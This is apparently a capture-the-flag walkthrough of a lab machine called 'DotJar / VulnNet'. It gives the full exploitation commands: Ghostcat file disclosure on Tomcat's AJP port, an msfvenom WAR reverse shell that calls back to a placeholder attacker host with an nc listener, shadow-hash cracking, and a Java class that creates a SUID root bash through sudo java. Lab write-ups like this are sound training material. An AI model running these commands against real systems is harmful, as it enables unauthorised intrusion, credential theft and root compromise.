# DotJar / VulnNet – Full Exploitation Walkthrough

> **Note:** All sensitive values such as IP addresses, credentials, and hashes are redacted.

---

## 1. Initial Reconnaissance

### 1.1 Network Scanning

We begin by scanning the target to identify open ports and services.

```bash
nmap -sC -sV -p- <TARGET_IP>
```

### 1.2 Results

The scan reveals the following critical services:

| Port | Service | Description                     |
| ---- | ------- | ------------------------------- |
| 22   | SSH     | OpenSSH                         |
| 8080 | HTTP    | Apache Tomcat 9.0.30            |
| 8009 | AJP     | Apache JServ Protocol (AJP/1.3) |

The exposed **AJP (8009)** service suggests potential exploitation via **Ghostcat (CVE-2020-1938)**.

---

## 2. Exploiting Ghostcat (CVE-2020-1938)

### 2.1 Vulnerability Overview

Ghostcat allows unauthenticated file disclosure when AJP is exposed without restrictions.

### 2.2 Reading Sensitive Files

Using a Ghostcat exploitation script, we read Tomcat configuration files.

```bash
python3 ghost.py <TARGET_IP> 8009 WEB-INF/web.xml
```

### 2.3 Credential Disclosure

The `web.xml` file discloses hardcoded Tomcat credentials:

```text
<redacted_user>:<redacted_password>
```

These credentials belong to a Tomcat Manager user.

---

## 3. Tomcat Manager Exploitation (WAR Upload)

### 3.1 Verifying Manager Access

We verify access to the Tomcat Manager text interface:

```bash
curl -u <redacted_user>:<redacted_password> \
http://<TARGET_IP>:8080/manager/text/list
```

Successful output confirms valid credentials.

---

### 3.2 Generating a WAR Reverse Shell

We generate a JSP-based reverse shell packaged as a WAR file.

```bash
msfvenom -p java/jsp_shell_reverse_tcp \
LHOST=<ATTACKER_IP> \
LPORT=<ATTACKER_PORT> \
-f war -o shell.war
```

---

### 3.3 Uploading the WAR File

Using the Tomcat Manager API, we deploy the WAR.

```bash
curl -u <redacted_user>:<redacted_password> \
--upload-file shell.war \
"http://<TARGET_IP>:8080/manager/text/deploy?path=/shell"
```

Deployment confirmation:

```text
OK - Deployed application at context path [/shell]
```

---

### 3.4 Triggering the Reverse Shell

The JSP shell requires parameters for callback host and port.

Listener:

```bash
nc -lvnp <ATTACKER_PORT>
```

Trigger:

```bash
curl "http://<TARGET_IP>:8080/shell/shell.jsp?h=<ATTACKER_IP>&p=<ATTACKER_PORT>"
```

A reverse shell is obtained as the **web user**.

---

## 4. Post-Exploitation – Backup Discovery

### 4.1 Enumerating Backups

From the shell, we inspect backup directories:

```bash
ls -lah /var/backups
```

A sensitive backup file is discovered:

```text
shadow-backup-alt.gz
```

---

### 4.2 Extracting the Backup

We decompress the backup file:

```bash
gunzip shadow-backup-alt.gz
```

This reveals a shadow file containing password hashes.

---

## 5. Credential Cracking

### 5.1 Extracting Relevant Hashes

We extract user hashes from the shadow file:

```bash
grep -E '^(root|jdk-admin|web):' shadow-backup-alt > hashes.txt
```

### 5.2 Cracking Passwords

Using John the Ripper with the RockYou wordlist:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
```

After cracking:

```bash
john --show hashes.txt
```

The **jdk-admin** password is recovered.

---

## 6. Privilege Escalation via Sudo Java

### 6.1 Sudo Permissions Check

Switching to the `jdk-admin` user:

```bash
su jdk-admin
```

Checking sudo permissions:

```bash
sudo -l
```

Output shows:

```text
(root) /usr/bin/java -jar *.jar
```

This allows execution of **any JAR file as root**.

---

### 6.2 Creating a Malicious Java Class

We create a Java class that sets the SUID bit on `/bin/bash`.

```java
public class Root {
    public static void main(String[] args) throws Exception {
        Runtime.getRuntime().exec(new String[]{
            "/bin/bash","-c",
            "cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash"
        });
    }
}
```

---

### 6.3 Compiling and Packaging the JAR

```bash
javac Root.java
jar cfe root.jar Root Root.class
```

---

### 6.4 Executing as Root

```bash
sudo /usr/bin/java -jar /tmp/root.jar
```

Spawning root shell:

```bash
/tmp/rootbash -p
```

---

## 7. Root Access Confirmed

```bash
whoami
id
```

Output confirms:

```text
uid=0(root)
```

---

## 8. Summary

* Exposed AJP led to Ghostcat file disclosure
* Tomcat credentials leaked from configuration
* WAR upload allowed remote code execution
* Backup shadow file enabled credential cracking
* `sudo java -jar` misconfiguration resulted in full root compromise

---

**End of Walkthrough**
